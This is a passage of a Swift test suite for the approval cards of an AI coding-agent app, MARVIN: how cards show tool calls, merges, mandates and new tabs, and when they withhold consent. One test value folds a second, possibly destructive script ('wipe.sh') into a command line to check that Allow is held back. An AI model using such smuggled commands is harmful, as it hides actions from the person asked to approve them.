            #","queue":{"kind":"merge","proposal":"# + merge + #"},"replaces":{"target":"main","gate":"g"},"beside":["next"]}"#,
            #","queue":{"kind":"entries","entries":[{"id":"a","title":"A","brief":"b","posture":{"model":"m","thinkingMode":"high","permissionStrategy":"auto","mode":"agent"},"wider":["model"],"after":["b"],"kind":"tests","scopeRef":{"path":"p","heading":"h"}}],"warnings":["w"]},"rawAct":{"toolName":"propose_queue","input":{"entries":[]},"digest":"d","summary":"s","outward":false,"destructive":false}"#,
            #","queue":{"kind":"guard","command":"make a","previous":"make b"},"rawAct":{"toolName":"propose_guard","input":{"command":"make a"},"digest":"d","summary":"s","outward":false,"destructive":false}"#,
            #","queue":{"kind":"hold","entryId":"a","detail":"d"}"#,
            #","queue":{"kind":"mandate","label":"Plans","text":["t"],"askedBy":"supervisor","proposal":{"category":"confirms","mode":"on","tabs":"watched","perDay":5,"expiresAt":"2026-11-28T14:00:00.000Z","rules":["a"],"program":"night watch"},"replaces":{"id":"m","withdrawn":false}}"#,
            #","queue":{"kind":"command","text":["t"],"extra":"e","proposal":{"name":"n","command":"c","folder":".","limitSeconds":60,"startedBy":[],"perDay":1,"times":[],"events":[],"late":"skip","overlap":false,"afterCommit":false,"onlyYou":[],"pins":{}},"replaces":null}"#,
            #","queue":{"kind":"grant","text":["t"],"proposal":{"sessionId":"s","act":{},"pins":{},"expiresAt":"x"}}"#,
            #","queue":{"kind":"mandate-refused","mandateId":"m","label":"l","text":["t"]}"#,
            #","queue":{"kind":"command-refused","commandId":"m","text":["t"]}"#,
            #","queue":{"kind":"merge-refused","text":["t"]}"#,
            #","queue":{"kind":"guard-refused","text":["t"]}"#,
            #","queue":{"kind":"program","text":["t"]}"#,
            #","newTab":{"firstMessage":"m","title":"t","tree":{"baseRef":"r","baseSha":"s","mode":"worktree"},"posture":{"model":"m","modelLabel":"M","effort":"high","strategy":"auto","mode":"agent"},"wider":[],"requestedBy":{"kind":"user-message","ref":"r","at":"a"},"delegation":"observe","follow":{"until":"scope-met"}}"#,
            #","guardrail":{"kind":"budget","detail":"d","verb":"raise-cap"},"postureChange":{"from":{},"to":{},"widenedDimensions":[]},"heuristic":{"matched":"m"},"preview":{"kind":"merge-tree","verdict":"clean","behind":0,"added":1,"removed":0,"conflictFiles":[],"mergeNote":"n","branches":[{"branch":"b","commits":1,"filesChanged":1}]},"linkedConfirm":{"sessionId":"s","turnId":"t","toolUseId":"u","raisingRule":"r"},"origin":{"kind":"message"},"ledgerId":"l","burstRank":0,"resolvedBy":null,"resolvedAt":null,"modeAtCreation":"shadow","wakeId":"w","tabTitle":"t""#,
        ]
        for c in cards { runner.expect(item(c, kind: "queue")?.unread.map(\.title) ?? ["no card"], equals: [], String(c.prefix(40))) }
        // The keys a card is built with, read from the engine.
        let view = (EngineSource.files["inbox.rs"] ?? "").components(separatedBy: "pub fn project_inbox_item").last ?? ""
        let keys = view.matches(of: #/"([a-zA-Z]+)"/#).map { String($0.1) }.filter { !["open", "state", "label"].contains($0) }
        runner.expect(keys.count > 20, "the engine's keys were read")
        for k in Set(keys) { runner.expect(SupervisorInboxItem.unread(in: .object([k: .object([:])])), equals: [], "\(k) is known") }
    }
    runner.test("an act is said in words only when the words say all of it") {
        func said(_ tool: String, _ input: String) -> Bool { SupervisorCards.isSaidInWords(.init(toolName: tool, input: supJSON(input), summary: "s")) }
        runner.expect(said("close_session", #"{"marvinSessionId":"s","worktree":"merge"}"#), "a tab closed")
        runner.expect(!said("close_session", #"{"marvinSessionId":"s","worktree":"merge","push":true}"#), "with something new in it")
        runner.expect(!said("close_session", #"{"marvinSessionId":"s","worktree":"archive"}"#), "in a way this version does not know")
        runner.expect(said("send", #"{"marvinSessionId":"s","message":"m","kind":"instruction"}"#), "a message")
        runner.expect(!said("worktrees.merge", #"{"slugs":["a"],"push":true}"#), "a merge that also pushes")
        let close = SupervisorAct(summary: "Close tab s and archive it", toolName: "close_session", input: supJSON(#"{"marvinSessionId":"s","worktree":"archive"}"#))
        runner.expect(!close.words { _ in nil }.contains("keep"), "never said to keep what may be lost")
    }
    runner.test("a merge is said in lines anybody can read") {
        func act(_ input: String, _ tool: String = "worktrees.merge") -> SupervisorInboxItem.RawAct { .init(toolName: tool, input: supJSON(input), summary: "s") }
        let one = #""head":"85a0492e1c7f3b6d","branches":{"x":{"branch":"marvin/tab/x","tip":"4f1c2d3e5a6b7c8d"}}"#
        let whole = act(#"{"slugs":["x"],"seen":{"target":"main",\#(one)}}"#)
        let preview = try? JSONDecoder().decode(SupervisorInboxItem.Preview.self, from: Data(#"{"kind":"merge-tree","verdict":"behind","behind":1,"added":12,"removed":3,"conflictFiles":[],"branches":[{"branch":"marvin/tab/x","commits":3,"filesChanged":1}]}"#.utf8))
        runner.expect(SupervisorCards.merge(whole, preview) ?? [], equals: [
            .init("This branch", "marvin/tab/x at 4f1c2d3e5a: 3 commits, 1 file changed", isCode: true),
            .init("Goes into", "main at 85a0492e1c", isCode: true)], "which, how much, into what")
        runner.expect(SupervisorCards.merge(whole, nil)?.first?.text ?? "", equals: "marvin/tab/x at 4f1c2d3e5a", "an engine that did not count them")
        runner.expect(preview.map(SupervisorCards.ahead) ?? "", equals: "No conflicts · 1 commit behind · +12 −3 lines", "what git says")
        let all = #""head":"85a0492e1c7f3b6d","branches":{"x":{"branch":"b/x","tip":"1"},"y":{"branch":"b/y","tip":"2"}}"#
        runner.expect(SupervisorCards.merge(act(#"{"slugs":[],"seen":{"target":"main",\#(all)}}"#, "worktrees.merge-all"), nil)?.first ?? .init("", ""),
                      equals: .init("These branches", "b/x at 1\nb/y at 2", isCode: true), "all of them")
        for (why, other) in [
            ("a field more", #"{"slugs":["x"],"push":true,"seen":{"target":"main",\#(one)}}"#),
            ("a branch more", #"{"slugs":["x"],"seen":{"target":"main",\#(all)}}"#),
            ("another branch", #"{"slugs":["y"],"seen":{"target":"main",\#(one)}}"#),
            ("a slug that is no text", #"{"slugs":["x",5],"seen":{"target":"main",\#(one)}}"#),
            ("a target more", #"{"slugs":["x"],"seen":{"target":"main","also":"next",\#(one)}}"#),
            ("no target", #"{"slugs":["x"],"seen":{"target":"",\#(one)}}"#),
            ("no commits", #"{"slugs":["x"]}"#),
            ("more of a branch", #"{"slugs":["x"],"seen":{"target":"main","head":"1","branches":{"x":{"branch":"b","tip":"2","work":"w"}}}}"#),
        ] { runner.expect(SupervisorCards.merge(act(other), nil) == nil, "\(why): every field is shown as it is") }
        runner.expect(SupervisorCards.merge(act(#"{"slugs":["x"],"seen":{"target":"main",\#(one)}}"#, "worktrees.prepare-mr"), nil) == nil, "another act")
    }
    runner.test("an entry's settings are said in words, one this version does not know as well") {
        runner.expect(SupervisorQueuePresentation.postureLine(supJSON(#"{"permissionStrategy":"auto","mode":"agent","model":"claude-x","thinkingMode":"high","personality":"marvin","empty":null}"#)),
                      equals: "Permissions: Approves by itself · Mode: Agent · Model: claude-x · Effort: High · Personality: Marvin", "each")
        runner.expect(SupervisorQueuePresentation.postureLine(.null), equals: "The settings of a new tab", "none of its own")
        let e = item(#","queue":{"kind":"entries","entries":[{"id":"a","title":"A","brief":"b","kind":"tests","posture":{"mode":"plan"}}]}"#, kind: "queue")?.queue?.entries?.first
        runner.expect(e?.kind ?? "", equals: "tests", "its kind of work")
        runner.expect(e?.posture?["mode"].text ?? "", equals: "plan", "as it was sent")
    }
    runner.test("a permission card shows every field of the call") {
        let bash = SupervisorCards.parts(tool: "Bash", input: supJSON(#"{"command":"make a","run_in_background":true,"timeout":5000,"dangerouslyDisableSandbox":true}"#), name: "Command")
        runner.expect(bash.map(\.title), equals: ["The exact command", "Goes on in the background", "Time limit (ms)", "Dangerously disable sandbox"], "not only the command")
        let edit = SupervisorCards.parts(tool: "Edit", input: supJSON(#"{"file_path":"/w/a","old_string":"x","new_string":"","replace_all":true}"#), name: "Edit")
        runner.expect(edit.map { "\($0.title): \($0.text)" }, equals: ["File: /w/a", "Takes out: x", "Puts in: Nothing", "In every place it stands: Yes"], "an edit")
        runner.expect(edit.map(\.change), equals: [nil, .out, .in, nil], "what goes and what comes")
        runner.expect(SupervisorCards.parts(tool: "New", input: .null, name: "New tool"), equals: [.init("What it does", "New tool")], "nothing sent with it")
        runner.expect(SupervisorCards.parts(tool: "ExitPlanMode", input: supJSON(#"{"plan":"1. A","allowedPrompts":[{"tool":"Bash","prompt":"run tests"}]}"#), name: "x").map(\.title), equals: ["The plan", "Allowed prompts"], "what a plan allows with it")
        runner.expect(SupervisorCards.parts(tool: "ExitPlanMode", input: supJSON(#"{"plan":" "}"#), name: "x").map(\.text), equals: ["MARVIN sent no plan text. Keep planning and ask it to write the plan out."], "no plan")
    }
    func waiting(_ more: String) -> PendingConfirmInfo? {
        try? JSONDecoder().decode(PendingConfirmInfo.self, from: Data(#"{"turnId":"t","toolUseId":"u","toolName":"Bash"\#(more)}"#.utf8))
    }
    runner.test("in the Sessions pane, Allow stands only where the engine says that the line is the whole act") {
        runner.expect(waiting(#","excerpt":"make a","whole":true"#)?.showsAll == true, "it says so")
        runner.expect(waiting(#","excerpt":"npm test sh wipe.sh","whole":false"#)?.showsAll == false, "two lines folded into one: no guess of the app")
        runner.expect(waiting(#","excerpt":"make a""#)?.showsAll == false, "an engine that does not say it")
        runner.expect(waiting(#","whole":true"#)?.showsAll == false, "no line to read")
    }
    runner.test("why a card waits: the rule in plain words, then the engine's own reason") {
        runner.expect(waiting(#","raisedBy":"worktree-merge","reason":"Merge a into the current branch?""#)?.why ?? [],
                      equals: ["This merges work that is not the tab's own.", "Merge a into the current branch?"], "a merge")
        runner.expect(waiting(#","raisedBy":"gated","reason":"r""#)?.why ?? [], equals: ["r"], "an ordinary permission needs no more")
        runner.expect(waiting(#","raisedBy":"moon-phase","reason":"The moon is full.""#)?.why ?? [], equals: ["The moon is full."], "a rule this version does not know")
        runner.expect(waiting(#","raisedBy":"moon-phase""#)?.why ?? [], equals: ["The rule “Moon phase” asks. This version of the app does not know it."], "and gives no reason")
        runner.expect(waiting(#","reason":"r""#)?.why ?? [], equals: ["r"], "an engine that names no rule")
        runner.expect(waiting("")?.why ?? ["x"], equals: [], "nothing to say")
    }
    runner.test("every rule of the engine has plain words") {
        let source = (try? String(contentsOf: EngineSource.root.appendingPathComponent("rust/turns/src/confirms.rs"), encoding: .utf8)) ?? ""
        let rules = EngineSource.matches(#"Self::[A-Za-z]+ => "([a-z-]+)""#, in: source).map { $0.groups[1] }
        runner.expect(rules.contains("worktree-merge") && rules.count >= 10, "the rules are found")
        runner.expect(rules.filter { ConfirmRule.words($0) == nil }, equals: [], "each one")
        runner.expect(rules.compactMap(ConfirmRule.words).filter { w in rules.contains { $0.contains("-") && w.contains($0) } || w.contains("ADR") }, equals: [], "without a code")
    }
    runner.test("a question form keeps what it cannot read, and picks by the option, not by its label") {
        let f = AskForm(supJSON(#"{"questions":[{"question":"A?","header":"H","options":[{"label":"x","description":"d","preview":"p","cost":3},{"label":"x"},{"text":"no label"}]},{"question":"B?"}],"metadata":{"source":"s"}}"#))
        runner.expect(f.questions.count, equals: 1, "one that can be answered")
        runner.expect(f.questions.first?.options.map(\.id) ?? [], equals: ["0.0", "0.1"], "ids")
        runner.expect(f.questions.first?.options.first?.preview ?? "", equals: "p", "the preview")
        runner.expect(f.questions.first?.options.first?.unread.map(\.title) ?? [], equals: ["cost"], "a new field of an option")
        runner.expect(f.unread.map(\.title), equals: ["Question 1, option 3", "Question 2"], "what could not be read is there as it came")
        runner.expect(f.answers(picked: ["0": ["0.1"]], other: ["0": " later "]), equals: ["A?": "x,later"], "the words that are sent")
        runner.expect(f.isAnswered(picked: [:], other: ["0": " "]) == false && f.isAnswered(picked: ["0": ["0.0"]], other: [:]), "every question needs one")
    }
    runner.test("no card with a consent button cuts a text without saying so") {
        let app = EngineSource.root.appendingPathComponent("macos/MARVIN")
        func body(_ file: String, _ type: String) -> String {
            let text = (try? String(contentsOf: app.appendingPathComponent(file), encoding: .utf8)) ?? ""
            guard let start = text.range(of: "struct \(type): View") else { return "" }
            let rest = text[start.upperBound...]
            return String(rest[..<(rest.range(of: "\n}\n")?.lowerBound ?? rest.endIndex)])
        }
        for (file, type) in [("ConfirmSheet.swift", "ConfirmSheet"), ("ConfirmSheet.swift", "ConfirmCard"), ("SupervisorMergeViews.swift", "SupervisorMergeCardView"),
                             ("SupervisorQueueViews.swift", "SupervisorQueueCardView"), ("SupervisorInboxViews.swift", "SupervisorEscalationCard"),
                             ("SupervisorInboxViews.swift", "SupervisorNewTabCard"), ("SupervisorRightCards.swift", "SupervisorRightCard"), ("AskQuestionSheet.swift", "AskQuestionSheet")] {
            let b = body(file, type)
            runner.expect(!b.isEmpty, "\(type) is there")
            runner.expect(b.contains(type == "AskQuestionSheet" ? "ExactUnread(" : "ExactAct("), "\(type) shows the act with the shared view")
            // One line is right only for a fixed word and the title of the tab that asks.
            let cuts = b.components(separatedBy: "\n").filter { $0.contains(".lineLimit(") && !$0.contains("// fixed words") }
            runner.expect(cuts, equals: [], "\(type) cuts nothing by itself")
        }
        for type in ["ConfirmSheet", "ConfirmCard"] { runner.expect(body("ConfirmSheet.swift", type).contains("locked"), "\(type) holds its button back") }
    }
}

runner.suite("supervisor-broken-card") {
    let buttons = #"[{"id":"approve","label":"Allow","role":"consent","recommended":true,"requiresExpanded":false},{"id":"edit","label":"Edit…","role":"edit","recommended":false,"requiresExpanded":false},{"id":"deny","label":"Deny","role":"refuse","recommended":false,"requiresExpanded":false},{"id":"dismiss","label":"Dismiss","role":"dismiss","recommended":false,"requiresExpanded":false}]"#
    func fields(_ change: [String: String?]) -> String {
        var all = ["id": #""b""#, "revision": "3", "createdAt": #""2026-10-30T09:00:00Z""#, "sessionId": #""s""#, "tabTitle": #""Retry""#, "kind": #""confirm""#,
                   "escalatedBecause": #"{"code":"human-only","label":"Pushing is yours"}"#, "grounds": "[]", "actions": buttons, "state": #""open""#,
                   "rawAct": #"{"toolName":"Bash","input":{"command":"git push"},"summary":"git push","outward":true,"destructive":false}"#]
        for (k, v) in change { all[k] = v }
        return "{" + all.sorted { $0.key < $1.key }.map { "\"\($0.key)\":\($0.value)" }.joined(separator: ",") + "}"
    }
    func item(_ change: [String: String?]) -> SupervisorInboxItem? {
        SupervisorInboxItem.decodeList(Data(#"{"items":[\#(fields(change))]}"#.utf8))?.first
    }
    runner.test("a whole card is not broken") {
        let i = item([:])
        runner.expect(i?.isBroken == false && i?.actions.count == 4, "all buttons")
        runner.expect(item(["grounds": nil, "createdAt": nil, "tabTitle": nil])?.isBroken == false, "a part that may be left out")
    }
    runner.test("a card with one broken part stays in the list, with what could be read and no way to say yes") {
        let i = item(["linkedConfirm": #"{"sessionId":"s"}"#])
        runner.expect(i?.broken.map(\.title) ?? [], equals: ["The question of the tab it belongs to"], "the part has a name")
        runner.expect(i?.broken.first?.text.contains(#""sessionId": "s""#) == true, "and stands there as it came")
        runner.expect(i?.unread ?? [.init("x", "")], equals: [], "once")
        runner.expect(i?.actions.map(\.id) ?? [], equals: ["deny", "dismiss"], "no consent, no edit")
        runner.expect(i.map { SupervisorCards.readable($0).map(\.text) } ?? [], equals: ["git push"], "the act")
        runner.expect(i.map(SupervisorCards.title) ?? "", equals: "Pushing is yours", "its title")
        runner.expect(i.map(SupervisorCards.brokenNote) ?? "", equals: "A part of this card cannot be read. You can say no here, but not yes. Answer it in the tab itself, or update MARVIN.", "what to do")
    }
    runner.test("every part is looked at") {
        for (key, value) in ["rawAct": #"{"toolName":"Bash"}"#, "preview": "3", "question": #"{"questions":[{"question":"A?","options":[{"label":"x"}]},{"question":"B?"}]}"#,
                             "recommendation": "{}", "grounds": #"[{"kind":"plan"}]"#, "newTab": "{}", "postureChange": "{}", "guardrail": "[]", "escalatedBecause": #""own""#,
                             "kind": "7", "state": "[]", "queue": #""merge""#] {
            let i = item([key: value])
            runner.expect(i?.isBroken == true, "\(key): seen")
            runner.expect(i?.actions.contains { ["consent", "edit"].contains($0.role) } == false, "\(key): no yes")
        }
        for queue in [#"{"kind":"entries","entries":[{"id":"A","title":"Search"}]}"#, #"{"kind":"guard","command":["rm"]}"#, #"{"kind":"merge","proposal":{"target":"next"}}"#,
                      #"{"kind":"command","proposal":{"command":4}}"#, #"{"kind":"mandate","text":["a",4]}"#, #"{"kind":"entries","warnings":"w"}"#] {
            runner.expect(item(["kind": #""queue""#, "queue": queue])?.isBroken == true, queue)
        }
        for tab in [#"{"firstMessage":"m","posture":{"strategy":["full"]}}"#, #"{"firstMessage":"m","wider":"model"}"#, #"{"firstMessage":"m","delegation":2}"#] {
            runner.expect(item(["kind": #""new-tab""#, "newTab": tab])?.isBroken == true, tab)
        }
    }
    runner.test("one button that cannot be read costs the consent, not the others") {
        let i = item(["actions": #"[{"id":"approve","label":"Allow","role":"consent"},{"id":"deny","label":"Deny","role":"refuse"},{"label":"x"},{"id":"dismiss","label":"Dismiss","role":"dismiss","recommended":false,"requiresExpanded":false}]"#])
        runner.expect(i?.actions.map(\.id) ?? [], equals: ["deny", "dismiss"], "no is still possible")
    }
    runner.test("a card without its id or its revision, or that is no card at all, still stands there") {
        for change in [["id": nil], ["revision": #""3""#]] as [[String: String?]] {
            runner.expect(item(change)?.isBroken == true && item(change)?.actions.isEmpty == true, "nothing can be sent")
        }
        let list = SupervisorInboxItem.decodeList(Data(#"{"items":[4,\#(fields([:]))]}"#.utf8)) ?? []
        runner.expect(list.count, equals: 2, "both are in the list")
        runner.expect(list.first?.broken ?? [], equals: [.init("The card", "4", isCode: true)], "as it came")
        runner.expect(list.first.map(SupervisorCards.title) ?? "", equals: "This needs your decision", "with a title")
        runner.expect(list.last?.isBroken == false, "the other one is whole")
    }
    runner.test("what the readable part shows") {
        let i = item(["kind": #""new-tab""#, "rawAct": nil, "preview": "3", "newTab": #"{"firstMessage":"Do it","title":"Retry"}"#,
                      "question": #"{"questions":[{"question":"A?","options":[{"label":"x"},{"label":"y"}]}]}"#,
                      "queue": #"{"kind":"entries","text":["One","Two"],"command":"make","entries":[{"id":"A","title":"Search","brief":"b"}]}"#])
        runner.expect(i.map { SupervisorCards.readable($0).map { "\($0.title): \($0.text)" } } ?? [],
                      equals: ["Title: Retry", "The first message: Do it", "The question: A?\n• x\n• y", "What it says: One\nTwo", "The exact command: make", "Search: b"], "part by part")
    }
    runner.test("every card view leads a broken card to the one without a yes") {
        let text = (try? String(contentsOf: EngineSource.root.appendingPathComponent("macos/MARVIN/SupervisorInboxViews.swift"), encoding: .utf8)) ?? ""
        runner.expect(text.components(separatedBy: "if item.isBroken {\n            SupervisorBrokenCard(").count - 1, equals: 2, "in Needs you and in a tab's row")
    }
}

runner.suite("supervisor-care") {
    runner.test("every card of a new tab has the same shape, also one MARVIN raised itself") {
        let json = #"{"items":[{"id":"c","revision":1,"createdAt":"2026-10-30T09:00:00Z","sessionId":null,"kind":"new-tab","escalatedBecause":{"code":"shadow","label":"The pull would start this tab"},"grounds":[],"actions":[],"state":"open","newTab":{"firstMessage":"Do it","title":"Retry backoff","tree":{"baseRef":"next","baseSha":"0a1b2c3d4e5f","mode":"worktree"},"posture":{"model":"claude-opus-5-5","modelLabel":"Opus 5.5","effort":"high","strategy":"gated","mode":"agent"},"wider":["model"],"requestedBy":{"kind":"backlog","ref":"retry-backoff"},"delegation":"observe","follow":{"until":"merge-ready"}}}]}"#
        let item = (SupervisorInboxItem.decodeList(Data(json.utf8)) ?? []).first
        runner.expect(item?.newTab?.title ?? "", equals: "Retry backoff", "its title")
        runner.expect(item.map { SupervisorNewTabEdit.Fields($0).title } ?? "", equals: "Retry backoff", "also in the sheet that edits it")
        runner.expect(item?.newTab.map { SupervisorCards.facts($0).map { "\($0.title): \($0.text)" } } ?? [],
                      equals: ["Works in: A new copy of next at 0a1b2c3", "Permissions: Asks first", "Mode: Agent", "Model: Opus 5.5", "Effort: High", "The supervisor: Only watches", "It follows it: Until it can be merged"], "each term")
        runner.expect(item?.newTab.flatMap { SupervisorCards.askedForTab($0) } ?? "", equals: "MARVIN would start it for a backlog item.", "who asks")
        runner.expect(item?.newTab.map { SupervisorCards.notCompared($0) == nil } == true, "it was compared")
        func tab(_ value: String) -> SupervisorInboxItem? {
            SupervisorInboxItem.decodeList(Data(json.replacingOccurrences(of: #""firstMessage":"Do it""#, with: #""firstMessage":"Do it","notCompared":\#(value)"#).utf8))?.first
        }
        runner.expect(tab(#""You have no open tab to compare it with""#)?.newTab.flatMap(SupervisorCards.notCompared) ?? "",
                      equals: "Whether its settings are wider than your tabs' is not known. You have no open tab to compare it with.", "not compared is not the same as nothing wider")
        runner.expect(tab(#""x""#)?.unread ?? [.init("x", "")], equals: [], "a field the app knows")
        runner.expect(tab("null")?.newTab.map { SupervisorCards.notCompared($0) == nil } == true, "null: it was compared")
        runner.expect(tab(#""""#)?.newTab.flatMap(SupervisorCards.notCompared) ?? "", equals: "Whether its settings are wider than your tabs' is not known.", "without a reason")
        runner.expect(tab(#"{"a":1}"#)?.isBroken == true, "of another shape")
        let kinds = EngineSource.all(#"let by = json!\(\{"kind": "([a-z-]+)""#)
        runner.expect(kinds.isSuperset(of: ["user-message", "supervisor", "backlog"]), "who can ask is found in the engine")
        runner.expect(kinds.filter { SupervisorCards.askers[$0] == nil }.sorted(), equals: [], "each has plain words")
        let bare = SupervisorInboxItem.NewTab(firstMessage: "Do it")
        runner.expect(SupervisorCards.facts(bare).contains { $0.title == "Permissions" && $0.text == "This card does not say" }, "what a card leaves out is said")
    }
    func card(_ queue: String, act: String = "null", kind: String = "queue", actions: String = #"[{"id":"approve","label":"Allow this","role":"consent","recommended":true,"requiresExpanded":true},{"id":"dismiss","label":"Dismiss","role":"dismiss","recommended":false,"requiresExpanded":false}]"#, more: String = "") -> SupervisorInboxItem? {
        let json = #"{"items":[{"id":"c","revision":1,"createdAt":"2026-10-30T09:00:00Z","sessionId":null,"kind":"\#(kind)","escalatedBecause":{"code":"human-only","label":"Yours to give"},"grounds":[],"actions":\#(actions),"state":"open","queue":\#(queue),"rawAct":\#(act)\#(more)}]}"#
        return SupervisorInboxItem.decodeList(Data(json.utf8))?.first
    }
    let dismissOnly = #"[{"id":"dismiss","label":"Dismiss","role":"dismiss","recommended":false,"requiresExpanded":false}]"#
    runner.test("each card has a title in words, also one of a newer engine") {
        let t = { (q: String) in card(q).map(SupervisorCards.title) ?? "no card" }
        runner.expect(t(#"{"kind":"mandate","proposal":{"category":"plans"}}"#), equals: "Give a mandate?", "a mandate")
        runner.expect(t(#"{"kind":"mandate","proposal":{"category":"confirms","program":"night watch"}}"#), equals: "Let another program decide?", "for a program")
        runner.expect(t(#"{"kind":"command-refused","text":["Your command \"a\" no longer counts: it changed."]}"#), equals: "A command no longer counts", "an approval that ended")
        runner.expect(t(#"{"kind":"command-refused","text":["\"a\" was due at 08:00 and did not start."]}"#), equals: "A command did not start", "one start that did not happen")
        runner.expect(t(#"{"kind":"merge-refused","text":["a"]}"#), equals: "A standing merge no longer counts", "a merge that ended")
        runner.expect(t(#"{"kind":"guard-refused","text":["a"]}"#), equals: "The check before a tab no longer counts", "a check that ended")
        runner.expect(t(#"{"kind":"new-right"}"#), equals: "Yours to give", "a newer kind keeps the engine's title")
        let plan = card("null", act: #"{"toolName":"approve_plan","input":{"marvinSessionId":"s","plan":"1. A"},"summary":"x","outward":false,"destructive":false}"#, kind: "scope")
        runner.expect(plan.map(SupervisorCards.title) ?? "", equals: "Approve this plan?", "a plan")
        let close = card("null", act: #"{"toolName":"close_session","input":{},"summary":"x","outward":false,"destructive":false}"#, kind: "scope")
        runner.expect(close.map(SupervisorCards.isRight) == false, "closing a tab is no plan")
        runner.expect(["entries", "guard", "hold", "merge"].allSatisfy { card(#"{"kind":"\#($0)"}"#).map(SupervisorCards.isRight) == false }, "those have views of their own")
        runner.expect(card(#"{"kind":"new-right"}"#).map(SupervisorCards.isRight) == true, "a newer kind is drawn here")
    }
    runner.test("a card says who asks, and one that only tells asks for nothing") {
        runner.expect(card(#"{"kind":"mandate","askedBy":"supervisor"}"#).flatMap(SupervisorCards.asked) ?? "", equals: "The supervisor asks for this.", "the supervisor")
        let plan = card("null", act: #"{"toolName":"approve_plan","input":{},"summary":"x","outward":false,"destructive":false}"#, kind: "scope", more: #","tabTitle":"Retry""#)
        runner.expect(plan.flatMap(SupervisorCards.asked) ?? "", equals: "From the tab “Retry”.", "a plan's tab")
        runner.expect(card(#"{"kind":"grant"}"#).flatMap(SupervisorCards.asked) ?? "", equals: "You asked for this.", "the user")
        let told = card(#"{"kind":"program","text":["The program node (process 4) of a tab takes 9.1 GB.","It still runs."]}"#, actions: dismissOnly)
        runner.expect(told.map(SupervisorCards.onlyTells) == true && told.flatMap(SupervisorCards.asked) == nil, "tells")
        runner.expect(told.flatMap(SupervisorCards.next) == .limits, "no tab known: the limits")
        runner.expect(card(#"{"kind":"mandate-refused"}"#, actions: dismissOnly).flatMap(SupervisorCards.next) == .rights, "to the rights")
        runner.expect(card(#"{"kind":"merge-refused"}"#, actions: dismissOnly).flatMap(SupervisorCards.next) == .merge, "to the merge")
        runner.expect(card(#"{"kind":"guard-refused"}"#, actions: dismissOnly).flatMap(SupervisorCards.next) == .queue, "to the queue")
    }
    runner.test("the engine's sentences: a time, a level and a tab in words") {
        let id = "0b7c2f8e-0000-4000-8000-000000000001"
        let f = { (s: String) in SupervisorCards.plain(s, now: supNow, timeZone: supUTC) { $0 == id ? "Retry" : nil } }
        runner.expect(f("Until 2026-11-28T14:00:00.000Z. Take it back."), equals: "Until 28 Nov, 14:00. Take it back.", "time")
        runner.expect(f("Set to \"answer-questions\" or higher."), equals: "Set to “Answer questions” or higher.", "level")
        runner.expect(f("Close tab \(id), then tab 1b7c2f8e-0000-4000-8000-000000000001."), equals: "Close the tab “Retry”, then a tab.", "no id of a tab")
        runner.expect(f("answer-questions stays a word"), equals: "answer-questions stays a word", "only the quoted level")
    }
    runner.test("an act is shown whole: a command as it stands, other fields by name") {
        let act = { (tool: String, input: String) in SupervisorCards.parts(.init(toolName: tool, input: supJSON(input), summary: "s")) }
        runner.expect(act("Bash", #"{"command":"make a && b","description":"Build"}"#),
                      equals: [.init("The exact command", "make a && b", isCode: true), .init("What the tab says it is", "Build")], "a command")
        runner.expect(act("Edit", #"{"new_string":"b","file_path":"/w/a","old_string":"a","replace_all":true}"#).map(\.title),
                      equals: ["File", "Takes out", "Puts in", "In every place it stands"], "an edit, in the order it is read")
        runner.expect(act("New", #"{"someField":{"a":1},"paths":["x","y"]}"#), equals: [.init("Paths", "x\ny"), .init("Some field", "{\n  \"a\": 1\n}", isCode: true)], "nothing is left out")
        runner.expect(SupervisorCards.parts(.init(toolName: "x", summary: "Do it")), equals: [.init("What it does", "Do it")], "no input")
        runner.expect(act("New", #"{"marvinSessionId":"0b7c"}"#), equals: [.init("Tab", "Its title is not known")], "a tab nobody can name: no id")
        runner.expect(SupervisorCards.isSaidInWords(.init(toolName: "close_session", summary: "s")) && !SupervisorCards.isSaidInWords(.init(toolName: "Write", summary: "s")), "a file's text is more than its name")
    }
    runner.test("a plan the list has shortened says so") {
        let i = card("null", act: #"{"toolName":"approve_plan","input":{"plan":"1. A"},"summary":"x","outward":false,"destructive":false,"shortened":{"field":"plan","shown":4000,"of":9120}}"#, kind: "scope")
        runner.expect(i?.rawAct?.shortened == .init(field: "plan", shown: 4000, of: 9120), "the rest is known to be missing")
    }
    runner.test("a mandate beside the one it takes the place of") {
        let terms = supJSON(#"{"category":"questions","mode":"on","tabs":"watched","perDay":20,"expiresAt":"2026-11-28T14:00:00.000Z"}"#)
        runner.expect(SupervisorCards.mandateLine(terms, now: supNow, timeZone: supUTC) ?? "", equals: "On · 20 a day · tabs it watches · until 28 Nov", "a proposal has no id")
        runner.expect(SupervisorCards.mandateLine(.null) == nil, "nothing to replace")
    }
    runner.test("a command's terms, and only what changes beside the old ones") {
        let old = SupervisorCommand(id: "c", name: "n", command: "make a", limitSeconds: 600, bySupervisor: true, perDay: 10, pins: ["/w/a.sh"])
        let new = SupervisorCommand(id: "n", name: "n", command: "make a", limitSeconds: 5_400, times: [.at("08:00", days: [1, 2, 3, 4, 5])], events: ["branch-merged"], perDay: 10, pins: ["/w/a.sh"])
        let f = SupervisorCards.facts(new, replacing: old)
        runner.expect(f.first { $0.title == "Who starts it" }?.text ?? "", equals: "Only you\nMon–Fri at 08:00\nAfter a merge", "starters")
        runner.expect(f.first { $0.title == "Ends after" }.map { [$0.before ?? "", $0.text] } ?? [], equals: ["10 min", "1 h 30 min"], "changed")
        runner.expect(f.first { $0.title == "A day" }.map { $0.before == nil } == true, "the same")
        runner.expect(f.first { $0.title == "If it cannot then" }?.before ?? "", equals: "Nothing", "new")
        let warned = SupervisorCards.split(command: ["These files may change: a.sh. It then runs what the main checkout's commit holds."])
        runner.expect(warned.more.count == 1 && warned.told.isEmpty, "that a tab can change what it runs is never folded away")
        let s = SupervisorCards.split(command: ["It is ended after 600 seconds if it still runs.", "Not checked: what these files do.", "Look at a.sh: it names a key.", "Something newer."])
        runner.expect(s.told.count, equals: 1, "the facts say it")
        runner.expect(s.more.count, equals: 3, "what only the engine can say stays in sight")
    }
    runner.test("a new tab: its settings in words, what is wider is marked, nothing is guessed") {
        let t = SupervisorInboxItem.NewTab(firstMessage: "m", tree: .init(baseRef: "main", baseSha: "85a0492e1c"), posture: .init(modelLabel: "Opus 5.5", effort: "high", strategy: "gated", mode: "plan"),
                                           wider: ["model", "advisorModel"], delegation: "answer-questions", follow: "merge-ready")
        runner.expect(SupervisorCards.facts(t).map { "\($0.title): \($0.text)\($0.widens ? " (wider)" : "")" },
                      equals: ["Works in: A new copy of main at 85a0492", "Permissions: Asks first", "Mode: Plan", "Model: Opus 5.5 (wider)", "Effort: High",
